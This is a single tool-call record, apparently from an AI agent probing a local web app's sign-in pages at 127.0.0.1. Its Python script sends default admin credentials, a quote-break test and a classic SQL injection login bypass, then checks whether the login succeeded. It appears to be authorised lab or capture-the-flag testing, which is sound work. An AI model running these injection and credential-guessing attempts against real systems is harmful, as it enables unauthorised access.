# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse\n\ndef post(path, fields):\n    b=urllib.parse.urlencode(fields)\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=10)\n    c.request('POST',path,b,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); body=r.read().decode(errors='replace'); c.close()\n    return r.status, r.getheader('Location'), len(body), len(body)\n\ndef post2(path, fields):\n    b=urllib.parse.urlencode(fields)\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=10)\n    c.request('POST',path,b,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); body=r.read().decode(errors='replace'); c.close()\n    return r.status, r.getheader('Location'), len(body), ('Sign In' in body or 'Sign in' in body)\n\nfor f in [\n  {'username':'admin','password':'admin'},\n  {\"username\":\"admin'\",'password':'x'},\n  {\"username\":\"admin' or '1'='1\",\"password\":\"x' or '1'='1\"},\n  {'email':'a@b.com','password':'x'},\n]:\n    print(repr(f), post2('/signin.html', f))\n    print(repr(f), post2('/signin.php', f))\nPY"},"identifier":"signin_post_recheck"}
```

